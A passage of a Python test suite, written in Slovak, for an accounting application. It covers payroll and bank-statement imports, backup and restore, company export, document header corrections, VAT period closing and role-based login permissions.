    r = C.post(V + "/import/mrp-payroll", content=_mrp_dbf([(200, "ZÁKLADNÁ MZDA", 1, "A", 100, "", "331", None)], month=3))
    assert r.status_code == 400 and "200 Základná mzda" in r.json()["detail"]
    assert C.post(V + "/import/mrp-payroll", content=b"\x03" + b"x" * 200).status_code == 400
    assert len(C.get(V + "/documents?status=&kind=MZ").json()) == 2          # chybné súbory nezaložili nič
    # mzdy od iného spracovateľa: mzdový doklad ručne z riadkov rekapitulácie
    m = C.post(V + "/documents", json={"kind": "MZ", "date_issue": "2047-10-31", "date_tax": "2047-10-31", "text": "Mzdy 10/2047", "post": True, "entries": [
        {"date": "2047-10-31", "text": "Hrubé mzdy", "md": "521", "d": "331", "amount": 1000}, {"date": "2047-10-31", "text": "Preddavok na daň", "md": "331", "d": "342", "amount": 100}]}).json()
    assert m["kind"] == "MZ" and m["number"].startswith("MZ") and m["status"] == "posted"
    # úhrada preddavku dane: predčíslie 500259 v IBAN-e správcu dane -> účet 342, DPH -> 343
    ib = lambda tax: taxacct.iban(taxacct.prefixes()[tax][0], "8000000007")
    ntry = lambda amt, iban: f"""<Ntry><Amt Ccy="EUR">{amt}</Amt><CdtDbtInd>DBIT</CdtDbtInd><BookgDt><Dt>2047-12-10</Dt></BookgDt><NtryDtls><TxDtls>
      <RltdPties><Cdtr><Nm>Financne riaditelstvo SR</Nm></Cdtr><CdtrAcct><Id><IBAN>{iban}</IBAN></Id></CdtrAcct></RltdPties></TxDtls></NtryDtls></Ntry>"""
    camt = f"""<?xml version="1.0"?><Document xmlns="urn:iso:std:iso:20022:tech:xsd:camt.053.001.02"><BkToCstmrStmt><Stmt><Id>1</Id><ElctrncSeqNb>1</ElctrncSeqNb>
      <Acct><Id><IBAN>SK3112000000198742637541</IBAN></Id></Acct>{ntry("320.00", ib("zavisla"))}{ntry("50.00", ib("dph"))}</Stmt></BkToCstmrStmt></Document>"""
    s = C.post(V + "/inbox?filename=vypis.xml", content=camt.encode()).json()
    got = {e["amount"]: e["md"] for e in C.get(V + f"/documents/{s['doc_id']}").json()["entries"]}
    assert got == {320: "342", 50: "378.999"}


def test_backup_restore_and_company_export():
    """záloha databázy a príloh do ZIP, obnova vráti stav zálohy a sama si predtým odloží súčasný stav, automatických
    záloh ostáva nastavený počet, kľúč jednej firmy sa k zálohám nedostane; export firmy nesie jej záznamy, prílohy a denník,
    ktorý načíta Import denníka."""
    import io, tempfile, zipfile
    from app import backup, db
    folder = tempfile.mkdtemp()
    assert C.get("/api/v1/backups").json()["inside_data"]                       # predvolene v priečinku údajov - program na to upozorní
    assert C.put("/api/v1/backups/config", json={"dir": "zalohy", "keep": 3}).status_code == 400      # len celá cesta
    st = C.put("/api/v1/backups/config", json={"dir": folder, "keep": 3}).json()
    assert st["dir"] == folder and not st["inside_data"] and st["items"] == [] and st["last"] is None
    cid = C.post("/api/v1/companies", json={"name": "Zálohovaná s. r. o.", "ico": "12345678", "vat_payer": 0, "year": 2048}).json()["id"]
    V = f"/api/v1/c/{cid}"
    C.post(V + "/entries", json={"date": "2048-01-01", "md": "221", "d": "701", "amount": 500, "kind": "PS"})
    C.post(V + "/entries", json={"date": "2048-02-10", "md": "518", "d": "321", "amount": 123.45, "text": "Nájom", "partner": "Gama", "ref": "77"})
    doc = C.post(V + "/inbox?filename=zmluva.pdf", content=b"%PDF-1.4 zmluva").json()
    b = C.post("/api/v1/backups").json()
    assert b["kind"] == "rucna" and b["companies"] >= 1 and b["files"] >= 1 and b["entries"] >= 2 and not b["damaged"]
    z = zipfile.ZipFile(io.BytesIO(C.get(f"/api/v1/backups/{b['name']}").content))
    assert "dennik.sqlite" in z.namelist() and any(n.startswith(f"doklady/{cid}/") and n.endswith("zmluva.pdf") for n in z.namelist())
    # po zálohe pribudne firma a riadok, príloha sa stratí z disku; obnova vráti stav zálohy
    extra = C.post("/api/v1/companies", json={"name": "Po zálohe s. r. o.", "year": 2048}).json()["id"]
    C.post(V + "/entries", json={"date": "2048-03-01", "md": "501", "d": "211", "amount": 9})
    import pathlib
    pathlib.Path(C.get(V + f"/documents/{doc['id']}").json()["file_path"]).unlink()
    rows = lambda: len(C.get(V + "/journal?date_from=2048-01-01&date_to=2048-12-31").json())
    assert rows() == 3 and C.get(V + f"/documents/{doc['id']}/file").status_code == 404
    assert C.post(f"/api/v1/backups/{b['name']}/restore", json={}).status_code == 400            # bez potvrdenia názvom nie
    assert C.post("/api/v1/backups/dennik-x.zip/restore", json={"confirm": "dennik-x.zip"}).status_code == 400
    r = C.post(f"/api/v1/backups/{b['name']}/restore", json={"confirm": b["name"]}).json()
    assert r["restored"] == b["name"] and "pred-obnovou" in r["safety"] and r["files"] >= 1
    assert rows() == 2 and C.get(f"/api/v1/c/{extra}/lookups").status_code == 404
    assert C.get(V + f"/documents/{doc['id']}/file").content == b"%PDF-1.4 zmluva"
    tb = C.get(V + "/reports/trial-balance?date_from=2048-01-01&date_to=2048-12-31").json()
    assert abs(tb["check"]["sum_md"] - tb["check"]["sum_d"]) < 0.01
    assert C.post(V + "/entries", json={"date": "2048-03-02", "md": "501", "d": "211", "amount": 5}).status_code == 200    # po obnove sa dá ďalej účtovať
    # záloha pred obnovou vráti stav spred obnovy (firma založená po prvej zálohe je späť)
    C.post(f"/api/v1/backups/{r['safety']}/restore", json={"confirm": r["safety"]})
    assert C.get(f"/api/v1/c/{extra}/lookups").status_code == 200 and rows() == 3
    # príloha s cestou z iného počítača sa nájde v tunajšom priečinku príloh
    name = pathlib.Path(C.get(V + f"/documents/{doc['id']}").json()["file_path"]).name
    db.run("UPDATE documents SET file_path=? WHERE id=?", (f"C:\\Users\\iny\\AppData\\Local\\OpenDennik\\doklady\\{cid}\\{name}", doc["id"]))
    db.commit()
    assert C.get(V + f"/documents/{doc['id']}/file").status_code == 200
    n = backup.relocate_files(); db.commit()
    assert n == 1 and pathlib.Path(C.get(V + f"/documents/{doc['id']}").json()["file_path"]).exists()
    db.commit()
    # automatická záloha: čerstvá záloha existuje, ďalšia sa nerobí; z automatických ostávajú posledné tri
    assert backup.auto() is None
    for _ in range(4):
        backup.make("auto")
    kinds = [x["kind"] for x in C.get("/api/v1/backups").json()["items"]]
    assert kinds.count("auto") == 3 and kinds.count("rucna") == 1 and kinds.count("pred-obnovou") == 2
    # kľúč viazaný na jednu firmu sa k zálohám celého programu nedostane
    key = C.post("/api/v1/api-keys", json={"name": "klient", "role": "full", "company_id": cid}).json()["key"]
    assert C.get("/api/v1/backups", headers={"x-api-key": key}).status_code == 403
    assert C.post("/api/v1/backups", headers={"x-api-key": key}).status_code == 403
    # export firmy: záznamy, prílohy a denník, ktorý prejde kontrolou Importu denníka v novej firme
    z = zipfile.ZipFile(io.BytesIO(C.get(V + "/export/company.zip").content))
    data = json.loads(z.read("firma.json"))
    assert data["company"]["ico"] == "12345678" and len(data["tables"]["entries"]) == 3 and "api_keys" not in data["tables"]
    assert any(n.startswith("doklady/") and n.endswith("zmluva.pdf") for n in z.namelist())
    new = C.post("/api/v1/companies", json={"name": "Prevzatá s. r. o.", "vat_payer": 0, "year": 2048}).json()["id"]
    rep = C.post(f"/api/v1/c/{new}/import/journal-csv?dry=1", content=z.read("dennik.csv")).json()
    assert rep["error_count"] == 0 and rep["rows"] == 3 and rep["kinds"].get("PS") == 1 and rep["new_partner_count"] == 1


def test_document_header_can_be_corrected():
    """hlavička dokladu sa dá opraviť po založení. Riadky idú s ňou (dátum dodania a s ním obdobie DPH, partner, VS),
    zamknuté obdobie sa nemení, duplicitné číslo faktúry sa odmietne a zmena VS so spárovanou úhradou žiada potvrdenie."""
    cid = C.post("/api/v1/companies", json={"name": "Hlavičková s. r. o.", "vat_payer": 1, "ic_dph": "SK2020000021", "year": 2049, "iban": "SK3112000000198742637541"}).json()["id"]
    V = f"/api/v1/c/{cid}"
    # faktúra nahratá ako PDF dostala dátum nahratia: dodanie patrí do januára, nie do februára
    d = C.post(V + "/documents", json={"kind": "FP", "partner": "Dodávateľ Alfa", "ext_number": "F-100", "date_issue": "2049-02-03", "date_tax": "2049-02-03",
                                       "date_due": "2049-02-17", "post": True, "lines": [{"account": "518", "base": 100, "vat_code": "N23"}]}).json()
    box = lambda per: C.get(V + f"/vat/{per}").json()["dph"]["rows"]
    assert box("2049-02")["r21"] == 23 and box("2049-01")["r21"] == 0 and d["vs"] == "100"
    r = C.patch(V + f"/documents/{d['id']}", json={"date_tax": "2049-01-28", "date_issue": "2049-01-30", "partner": "Dodávateľ Beta", "ext_number": "F-200", "date_due": "2049-02-28", "text": "Servis"}).json()
    assert r["changed"] == ["date_due", "date_issue", "date_tax", "ext_number", "partner_id", "text", "vs"] and r["rows"] == {"date": 2, "partner": 2, "ref": 2}
    assert r["partner"] == "Dodávateľ Beta" and r["vs"] == "200" and r["date_due"] == "2049-02-28" and r["status"] == "posted"
    assert {e["date"] for e in r["entries"]} == {"2049-01-28"} and {e["ref"] for e in r["entries"]} == {"200"} and {e["partner"] for e in r["entries"]} == {"Dodávateľ Beta"}
    assert box("2049-01")["r21"] == 23 and box("2049-02")["r21"] == 0
    item = next(x for x in C.get(V + "/reports/open-items").json() if x["ref"] == "200")
    assert item["partner"] == "Dodávateľ Beta" and item["balance"] == -123
    assert C.patch(V + f"/documents/{d['id']}", json={"text": "Servis"}).json()["changed"] == []
    # číslo faktúry, ktoré od toho istého partnera už je; rok dokladu sa nemení; prázdny dátum dodania nie
    C.post(V + "/documents", json={"kind": "FP", "partner": "Dodávateľ Beta", "ext_number": "F-300", "date_issue": "2049-03-01", "lines": [{"account": "518", "base": 10, "vat_code": "N23"}]})
    r = C.patch(V + f"/documents/{d['id']}", json={"ext_number": "F-300"})
    assert r.status_code == 400 and "už je v programe" in r.json()["detail"]
    assert "iného roka" in C.patch(V + f"/documents/{d['id']}", json={"date_issue": "2050-01-02"}).json()["detail"]       # zaúčtovaný doklad číslo nemení
    assert C.patch(V + f"/documents/{d['id']}", json={"date_tax": ""}).status_code == 400
    assert "zaúčtovaného" in C.patch(V + f"/documents/{d['id']}", json={"total": 999}).json()["detail"]
    # úhrada spárovaná cez VS: zmena VS žiada potvrdenie, bez neho sa nič nezmení
    C.post(V + "/entries", json={"date": "2049-02-20", "md": "321", "d": "221", "amount": 123, "partner": "Dodávateľ Beta", "ref": "200", "kind": "BV"})
    r = C.patch(V + f"/documents/{d['id']}", json={"vs": "201"}).json()
    assert "needs_confirm" in r and C.get(V + f"/documents/{d['id']}").json()["vs"] == "200"
    assert C.patch(V + f"/documents/{d['id']}", json={"vs": "201", "force": True}).json()["vs"] == "201"
    C.patch(V + f"/documents/{d['id']}", json={"vs": "200", "force": True})
    # zamknuté obdobie: dátum ani číslo sa nezmenia, text a splatnosť áno (partner a VS do uzavretia roka: test_bk17)
    C.patch(V, json={"locked_until": "2049-01-31"})
    for patch in ({"date_tax": "2049-02-05"}, {"ext_number": "F-201"}):
        r = C.patch(V + f"/documents/{d['id']}", json=patch)
        assert r.status_code == 400 and "zamknuté" in r.json()["detail"], patch
    assert C.patch(V + f"/documents/{d['id']}", json={"text": "Servis kotla", "date_due": "2049-03-05"}).json()["changed"] == ["date_due", "text"]
    assert box("2049-01")["r21"] == 23 and not [p for p in C.get(V + "/lookups").json()["partners"] if p["name"] == "Niekto iný"]
    C.patch(V, json={"locked_until": None})
    # neskoro doručená faktúra - odpočet v neskoršom období, základ ostáva v nákladoch januára; prázdna hodnota ho vráti
    r = C.patch(V + f"/documents/{d['id']}", json={"vat_period": "03/2049"}).json()
    assert r["vat_period"] == "2049-03" and r["rows"] == {"vat_period": 2} and r["changed"] == ["vat_period"]
    assert box("2049-01")["r21"] == 0 and box("2049-03")["r21"] == 23              # faktúra F-300 z marca je len návrh
    assert {e["date"] for e in C.get(V + f"/documents/{d['id']}").json()["entries"]} == {"2049-01-28"}
    assert "§ 51 ods. 2" in C.patch(V + f"/documents/{d['id']}", json={"vat_period": "2050-01"}).json()["note"]     # iný rok ako dodanie: upozornenie
    assert "note" not in C.patch(V + f"/documents/{d['id']}", json={"vat_period": "2049-03"}).json()
    assert "pred dodaním" in C.patch(V + f"/documents/{d['id']}", json={"vat_period": "2048-12"}).json()["detail"]
    assert C.patch(V + f"/documents/{d['id']}", json={"vat_period": "marec"}).status_code == 400
    C.patch(V, json={"locked_until": "2049-02-28"})
    assert "zamknuté" in C.patch(V + f"/documents/{d['id']}", json={"vat_period": "2049-02"}).json()["detail"]      # február je už podaný
    C.patch(V, json={"locked_until": None})
    assert C.patch(V + f"/documents/{d['id']}", json={"vat_period": ""}).json()["vat_period"] is None and box("2049-01")["r21"] == 23
    # doklad zo schránky: po doplnení hlavičky a sumy sa dá navrhnúť predkontácia; vystavená faktúra sa v hlavičke neopravuje
    up = C.post(V + "/inbox?filename=sken.pdf", content=b"%PDF-1.4 x").json()
    r = C.patch(V + f"/documents/{up['id']}", json={"partner": "Dodávateľ Beta", "ext_number": "2049/15", "date_issue": "2049-03-10", "date_tax": "2049-03-08", "total": 61.5}).json()
    assert r["total"] == 61.5 and r["vs"] == "204915" and r["status"] == "inbox"
    assert up["number"] != r["number"] and r["number"].startswith("FP2049-")      # nahraté dnes, patrí do roka 2049: číslo z radu toho roka
    p = C.post(V + f"/documents/{up['id']}/propose").json()
    assert p["status"] == "proposed" and round(sum(e["amount"] for e in p["entries"]), 2) == 61.5 and {e["date"] for e in p["entries"]} == {"2049-03-08"}
    fv = C.post(V + "/invoices", json={"kind": "FV", "partner": "Odberateľ", "date_issue": "2049-03-01", "date_tax": "2049-03-01", "lines": [{"text": "Práca", "qty": 1, "price": 10, "vat_code": "V23"}]}).json()
    assert C.patch(V + f"/documents/{fv['id']}", json={"text": "x"}).status_code == 400
    # kľúč s rolou draft zaúčtovaný doklad neopraví
    key = C.post("/api/v1/api-keys", json={"name": "návrhy", "role": "draft", "company_id": cid}).json()["key"]
    assert C.patch(V + f"/documents/{d['id']}", headers={"x-api-key": key}, json={"text": "y"}).status_code == 403


def test_period_end_checks():
    """kontrola obdobia pred uzavretím - dvojitá faktúra, záporná pokladnica, zostatok 395, nezvyčajná súvzťažnosť,
    saldokonto bez partnera, tržba bez kódu DPH a účet 343 proti priznaniu; čistá firma nemá nálezy."""
    cid = C.post("/api/v1/companies", json={"name": "Kontrolná s. r. o.", "vat_payer": 1, "ic_dph": "SK2020000032", "year": 2051}).json()["id"]
    V = f"/api/v1/c/{cid}"
    chk = lambda per="2051-03": {c["code"]: c for c in C.get(V + f"/checks/{per}").json()["checks"]}
    far = C.get(V + "/checks/2051-03").json()       # prázdne obdobie je v poriadku; rok po poslednom overenom má len upozornenie na parametre
    assert [c["code"] for c in far["checks"] if c["level"] != "ok"] == ["params"] and not far["errors"] and C.get(V + "/checks/marec").status_code == 400
    fp = {"kind": "FP", "partner": "Dvojitý dodávateľ", "ext_number": "A-1", "date_issue": "2051-03-05", "post": True, "lines": [{"account": "518", "base": 100, "vat_code": "N23"}]}
    C.post(V + "/documents", json=fp)
    assert chk()["vat_account"]["level"] == "ok" and chk()["dup_invoice"]["level"] == "ok"      # odpočet 23 na 343 = nadmerný odpočet z priznania
    again = C.post(V + "/documents", json={**fp, "ext_number": "a 1"}).json()                           # tá istá faktúra inak napísaná: najprv otázka, nič sa nezapíše
    assert "už je v dokladoch" in again.get("needs_confirm", "") and "id" not in again
    C.post(V + "/documents", json={**fp, "force": True})
    C.post(V + "/documents", json={"kind": "PD", "date_issue": "2051-03-10", "post": True, "money": {"account": "211", "lines": [{"account": "501", "out": 50}]}})
    C.post(V + "/entries", json={"date": "2051-03-12", "md": "395", "d": "221", "amount": 70, "text": "neznáma platba"})
    C.post(V + "/entries", json={"date": "2051-03-15", "md": "311", "d": "602", "amount": 100, "text": "tržba bez kódu"})
    C.post(V + "/entries", json={"date": "2051-03-16", "md": "518", "d": "602", "amount": 5, "text": "preklep"})
    C.post(V + "/documents", json={"kind": "FP", "partner": "Čaká", "ext_number": "N-9", "date_issue": "2051-03-20", "lines": [{"account": "518", "base": 10, "vat_code": "N23"}]})
    r = C.get(V + "/checks/2051-03").json()
    c = {x["code"]: x for x in r["checks"]}
    assert not r["ok"] and r["errors"] == 2 and c["dup_invoice"]["level"] == "err" and "A-1" in c["dup_invoice"]["items"][0]["label"]
    assert c["cash_negative"]["level"] == "err" and "10.03.2051" in c["cash_negative"]["items"][0]["label"]
    assert c["zero_395"]["level"] == "warn" and "70,00" in c["zero_395"]["text"] and c["zero_261"]["level"] == "ok"
    assert c["odd_pairs"]["count"] == 1 and "náklad proti výnosu" in c["odd_pairs"]["items"][0]["label"]
    assert c["open_items"]["count"] == 1 and "chýba partner a VS" in c["open_items"]["items"][0]["label"]
    assert c["revenue_no_vat"]["count"] == 2 and c["vat_vs_revenue"]["level"] == "warn" and "105,00" in c["vat_vs_revenue"]["text"]
    assert c["pending"]["count"] == 1 and c["pending"]["items"][0]["doc_id"] and c["bank_balance"]["level"] == "ok"
    assert chk("2051-Q1")["dup_invoice"]["level"] == "err" and chk("2051-04")["dup_invoice"]["level"] == "ok"
    # neplatiteľ: kontroly DPH sa nerobia
    nid = C.post("/api/v1/companies", json={"name": "Neplatiteľ s. r. o.", "vat_payer": 0, "year": 2051}).json()["id"]
    assert not {"vat_account", "vat_vs_revenue", "revenue_no_vat"} & {x["code"] for x in C.get(f"/api/v1/c/{nid}/checks/2051-03").json()["checks"]}


def test_vat_period_closing_and_year_lock():
    """uzavreté obdobie DPH zakáže len to, čo mení DPH (zaúčtované riadky s kódom DPH); banka, mzdy
    a doklady bez DPH toho istého mesiaca sa účtujú ďalej. Neskorá faktúra ide cez odpočet v neskoršom období alebo cez otvorenie
    obdobia, kde je vidieť rozdiel oproti podanému stavu. Uzávierka roka zamkne celý rok."""
    cid = C.post("/api/v1/companies", json={"name": "Uzavretá DPH s. r. o.", "vat_payer": 1, "ic_dph": "SK2020000043", "year": 2052}).json()["id"]
    V = f"/api/v1/c/{cid}"
    fp = lambda num, day, post=True: C.post(V + "/documents", json={"kind": "FP", "partner": "Dodávateľ", "ext_number": num, "date_issue": day, "date_tax": day,
                                                                    "post": post, "lines": [{"account": "518", "base": 100, "vat_code": "N23"}]})
    a = fp("J-1", "2052-01-10").json()
    lock = lambda per="2052-01": C.get(V + f"/vat/{per}").json()["lock"]
    assert not lock()["closed"] and lock()["closed_at"] is None
    r = C.post(V + "/vat/2052-01/close").json()
    assert r["closed"] and r["actor"] and r["diff"] == [] and C.get(V + "/lookups").json()["company"]["vat_locked_until"] == "2052-01-31"
    assert C.post(V + "/vat/2052-01/close").status_code == 400
    # čo mení DPH, neprejde: nový zaúčtovaný doklad s DPH, zmena, zmazanie a odúčtovanie zaúčtovaného, zmena dátumu dodania v hlavičke
    r = fp("J-2", "2052-01-20")
    assert r.status_code == 400 and "DPH je uzavreté" in r.json()["detail"]
    vat_row = next(e for e in a["entries"] if e["md"] == "343")
    assert C.patch(V + f"/entries/{vat_row['id']}", json={"amount": 24}).status_code == 400
    assert C.delete(V + f"/entries/{vat_row['id']}").status_code == 400
    assert C.post(V + f"/documents/{a['id']}/unpost").status_code == 400
    assert "uzavreté" in C.patch(V + f"/documents/{a['id']}", json={"date_tax": "2052-02-02"}).json()["detail"]
    assert C.patch(V + f"/documents/{a['id']}", json={"text": "Servis", "date_due": "2052-02-28"}).status_code == 200
    # čo DPH nemení, ide ďalej: úhrada z banky, mzdy, interný doklad v tom istom mesiaci
    for md, d in (("321", "221"), ("521", "331"), ("551", "082")):
        assert C.post(V + "/entries", json={"date": "2052-01-31", "md": md, "d": d, "amount": 10}).status_code == 200
    # neskoro doručená faktúra: návrh sa dá založiť, zaúčtovať až s odpočtom v otvorenom období
    late = fp("J-3", "2052-01-25", post=False).json()
    assert late["status"] == "proposed" and C.post(V + f"/documents/{late['id']}/post").status_code == 400
    assert C.patch(V + f"/documents/{late['id']}", json={"vat_period": "2052-02"}).json()["vat_period"] == "2052-02"
    assert C.post(V + f"/documents/{late['id']}/post").json()["status"] == "posted"
    box = lambda per: C.get(V + f"/vat/{per}").json()["dph"]["rows"]["r21"]
    assert box("2052-01") == 23 and box("2052-02") == 23 and lock()["diff"] == []
    assert fp("F-1", "2052-02-05").status_code == 200                          # február je otvorený
    # otvorenie obdobia (dodatočné priznanie): doklad sa zaúčtuje a je vidieť rozdiel oproti podanému stavu
    r = C.post(V + "/vat/2052-01/reopen").json()
    assert not r["closed"] and r["reopened_at"] and C.post(V + "/vat/2052-01/reopen").status_code == 400
    assert fp("J-2", "2052-01-20").status_code == 200
    d = {x["row"]: x for x in lock()["diff"]}
    assert d["r21"] == {"row": "r21", "filed": 23, "now": 46} and lock()["filed_result"] == -23
    assert C.post(V + "/vat/2052-01/close").json()["diff"] == []
    nid = C.post("/api/v1/companies", json={"name": "Neplatiteľ rok s. r. o.", "vat_payer": 0, "year": 2053}).json()["id"]
    N = f"/api/v1/c/{nid}"
    assert C.post(N + "/vat/2053-01/close").status_code == 400
    # uzávierka roka zamkne celý rok; zrušenie uzávierky zámok vráti
    for md, d in (("221", "701"), ("701", "411")):
        C.post(N + "/entries", json={"date": "2053-01-01", "md": md, "d": d, "amount": 5000, "kind": "PS"})
    C.post(N + "/entries", json={"date": "2053-06-01", "md": "518", "d": "221", "amount": 100})
    assert C.post(N + "/year-close?year=2053").json()["locked_until"] == "2053-12-31"
    r = C.post(N + "/entries", json={"date": "2053-12-31", "md": "518", "d": "221", "amount": 1})
    assert r.status_code == 400 and "zamknuté" in r.json()["detail"]
    assert C.delete(N + "/year-close?year=2053").status_code == 200 and C.get(N + "/lookups").json()["company"]["locked_until"] is None
    assert C.post(N + "/entries", json={"date": "2053-12-31", "md": "518", "d": "221", "amount": 1}).status_code == 200


def test_logins_roles_and_company_membership():
    """Oddiel E: prvý používateľ je správca a zapne prihlasovanie; rola patrí dvojici používateľ - firma. Účtovník vidí len svoje
    firmy, junior len navrhuje, klient má len povolené cesty (žiadny denník), čitateľ len číta; kľúče a používateľov spravuje správca."""
    from app import db
    a_id = C.post("/api/v1/companies", json={"name": "Prvá s prihlásením s. r. o.", "vat_payer": 0, "year": 2054}).json()["id"]
    b_id = C.post("/api/v1/companies", json={"name": "Druhá s prihlásením s. r. o.", "vat_payer": 0, "year": 2054}).json()["id"]
    A, B = f"/api/v1/c/{a_id}", f"/api/v1/c/{b_id}"
    assert C.get("/api/v1/me").json()["mode"] == "single"
    try:
        assert C.post("/api/v1/users", json={"login": "sef", "name": "Šéf", "password": "kratke"}).status_code == 400
        boss = C.post("/api/v1/users", json={"login": "sef", "name": "Šéf Kancelárie", "password": "dlhe-heslo-1"}).json()
        assert boss["admin"] == 1                                              # prvý používateľ je vždy správca
        # od tejto chvíle bez prihlásenia nič, ani z miestneho počítača
        assert C.get("/api/v1/companies").status_code == 401 and C.get(A + "/journal").status_code == 401
        assert C.get("/api/v1/me").json() == {"mode": "login", "user": None, "roles": C.get("/api/v1/me").json()["roles"], "setup": False, "mail": False, "companies": []}
        admin = client()
        assert admin.post("/api/v1/login", json={"login": "sef", "password": "zle-heslo-000"}).status_code == 401
        assert admin.post("/api/v1/login", json={"login": "SEF", "password": "dlhe-heslo-1"}).json()["name"] == "Šéf Kancelárie"
        mk = lambda login, name: admin.post("/api/v1/users", json={"login": login, "name": name, "password": "heslo-" + login + "-123"}).json()["id"]
        acc, jun, own, stf, ro = mk("uctovnicka", "Účtovníčka"), mk("junior", "Junior"), mk("klient", "Klient Majiteľ"), mk("fakturant", "Fakturant"), mk("banka", "Banka")
        for uid, role in ((acc, "accountant"), (jun, "junior"), (own, "owner"), (stf, "staff"), (ro, "readonly")):
            assert admin.put(f"/api/v1/users/{uid}/companies/{a_id}", json={"role": role}).status_code == 200
        assert admin.put(f"/api/v1/users/{acc}/companies/{a_id}", json={"role": "boss"}).status_code == 400

        def session(login):
            s = client()
            assert s.post("/api/v1/login", json={"login": login, "password": "heslo-" + login + "-123"}).status_code == 200
            return s
        s_acc, s_jun, s_own, s_stf, s_ro = (session(x) for x in ("uctovnicka", "junior", "klient", "fakturant", "banka"))
        # účtovníčka: len svoja firma, účtuje, zamyká; nespravuje používateľov, kľúče ani firmy
        me = s_acc.get("/api/v1/me").json()
        assert [c["id"] for c in me["companies"]] == [a_id] and me["companies"][0]["role"] == "accountant"
        assert [c["id"] for c in s_acc.get("/api/v1/companies").json()] == [a_id]
        assert s_acc.get(B + "/journal").status_code == 403 and s_acc.get(A + "/journal").status_code == 200
        e = s_acc.post(A + "/entries", json={"date": "2054-02-01", "md": "501", "d": "211", "amount": 10})
        assert e.status_code == 200 and e.json()["status"] == "posted" and s_acc.get(A + "/lookups").json()["me"]["role"] == "accountant"
        assert s_acc.patch(A, json={"locked_until": "2054-01-31"}).status_code == 200 and s_acc.patch(A, json={"locked_until": None}).status_code == 200
        # vlastné heslo (staré musí sedieť, nové aspoň 10 znakov, iné zariadenia sa odhlásia, toto ostáva)
        other = session("fakturant")
        pw = lambda old, new: s_stf.post("/api/v1/me/password", json={"old": old, "new": new})
        assert pw("zle-heslo-0000", "nove-heslo-fakturant-1").status_code == 403 and pw("heslo-fakturant-123", "kratke").status_code == 400
        assert pw("heslo-fakturant-123", "heslo-fakturant-123").status_code == 400 and pw("heslo-fakturant-123", "nove-heslo-fakturant-1").status_code == 200
        assert s_stf.get("/api/v1/me").json()["user"]["login"] == "fakturant" and other.get("/api/v1/me").json()["user"] is None
        assert client().post("/api/v1/login", json={"login": "fakturant", "password": "heslo-fakturant-123"}).status_code == 401
        assert client().post("/api/v1/login", json={"login": "fakturant", "password": "nove-heslo-fakturant-1"}).status_code == 200
        assert C.post("/api/v1/me/password", json={"old": "x", "new": "y" * 12}).status_code in (400, 401)        # bez prihlásenia
        # Moje firmy - "pridelené mne" a stav DPH "odoslané klientovi"
        ov_admin, ov_acc = admin.get("/api/v1/overview").json(), s_acc.get("/api/v1/overview").json()
        assert not any(r["mine"] for r in ov_admin) and len(ov_admin) >= 2 and [(r["id"], r["mine"]) for r in ov_acc] == [(a_id, True)]
        per = (ov_acc[0].get("vat") or {}).get("period") or "2054-01"
        assert s_own.put(A + f"/vat/{per}/state", json={"state": "sent"}).status_code == 403 and s_acc.put(A + f"/vat/{per}/state", json={"state": "x"}).status_code == 400
        assert s_acc.put(A + f"/vat/{per}/state", json={"state": "sent"}).json() == {"period": per, "state": "sent"}
        if ov_acc[0].get("vat"):
            v2 = s_acc.get("/api/v1/overview").json()[0]["vat"]
            assert v2["state"] == "sent" and v2["state_by"] and v2["state_at"]
        assert s_acc.put(A + f"/vat/{per}/state", json={"state": None}).json()["state"] is None
        for call in (lambda: s_acc.get("/api/v1/users"), lambda: s_acc.post("/api/v1/companies", json={"name": "X"}), lambda: s_acc.get("/api/v1/api-keys"),
                     lambda: s_acc.post("/api/v1/api-keys", json={"name": "k", "role": "full", "company_id": b_id}), lambda: s_acc.get("/api/v1/backups"),
                     lambda: s_acc.post("/api/v1/fx/rates", json={"date": "2054-01-01", "currency": "USD", "rate": 1.1})):
            assert call().status_code == 403
        # junior: navrhuje, neúčtuje
        d = s_jun.post(A + "/documents", json={"kind": "FP", "partner": "Dodávateľ", "ext_number": "J1", "date_issue": "2054-02-02", "post": True, "lines": [{"account": "518", "base": 10}]}).json()
        assert d["status"] == "proposed" and s_jun.post(A + f"/documents/{d['id']}/post").status_code == 403
        # svoj návrh smie junior opraviť aj zmazať, zaúčtované nie
        d2 = s_jun.post(A + "/documents", json={"kind": "FP", "partner": "Dodávateľ", "ext_number": "J2", "date_issue": "2054-02-02", "lines": [{"account": "518", "base": 20}]}).json()
        row = d2["entries"][0]["id"]
        assert s_jun.patch(A + f"/entries/{row}", json={"text": "opravený text", "status": "posted"}).json()["status"] != "posted"
        assert s_jun.delete(A + f"/documents/{d2['id']}").status_code == 200
        assert s_acc.post(A + f"/documents/{d['id']}/post").json()["posted_by"] == "Účtovníčka"
        posted_row = s_acc.get(A + f"/documents/{d['id']}").json()["entries"][0]["id"]
        assert s_jun.patch(A + f"/entries/{posted_row}", json={"text": "x"}).status_code == 403 and s_jun.delete(A + f"/documents/{d['id']}").status_code == 403
        # klient majiteľ: faktúra (ako návrh, účet si nevyberá), doklady, saldokonto; žiadny denník, hlavná kniha ani nastavenia
        inv = s_own.post(A + "/invoices", json={"kind": "FV", "partner": "Odberateľ", "date_issue": "2054-02-03", "date_tax": "2054-02-03", "post": True,
                                                "lines": [{"text": "Práca", "qty": 1, "price": 100, "account": "211"}]})
        assert inv.status_code == 200 and inv.json()["status"] != "posted" and "entries" not in inv.json() and "ai_note" not in inv.json()
        rows = admin.get(A + f"/documents/{inv.json()['id']}").json()["entries"]            # účet si klient nevyberá, riadky čakajú na schválenie
        assert rows and all(e["status"] == "draft" and "211" not in (e["md"], e["d"]) for e in rows)
        # klient nevidí interné doklady, mzdy ani výpisy; predkontáciu a mená účtovníkov nedostane ani pri svojich
        internal = admin.post(A + "/documents", json={"kind": "ID", "date_issue": "2054-02-05", "text": "Interný", "lines": [{"account": "548", "base": 5}]}).json()["id"]
        listed = s_own.get(A + "/documents").json()
        assert all(d["kind"] in ("FV", "ZV", "FP", "ZP", "PD") and "created_by" not in d for d in listed) and s_own.get(A + f"/documents/{internal}").status_code == 404
        assert s_own.post(A + "/partners", json={"name": "Nový odberateľ", "iban": "SK3112000000198742637541"}).json()["iban"] is None
        # denník a hlavná kniha pre majiteľa až po zapnutí pri firme (fakturant ani potom)
        assert s_acc.patch(A, json={"client_books": 1}).status_code == 200
        assert s_own.get(A + "/journal").status_code == 200 and s_own.get(A + "/reports/trial-balance").status_code == 200 and s_stf.get(A + "/journal").status_code == 403
        assert s_own.post(A + "/entries", json={"date": "2054-02-01", "md": "501", "d": "211", "amount": 1}).status_code == 403
        s_acc.patch(A, json={"client_books": 0})
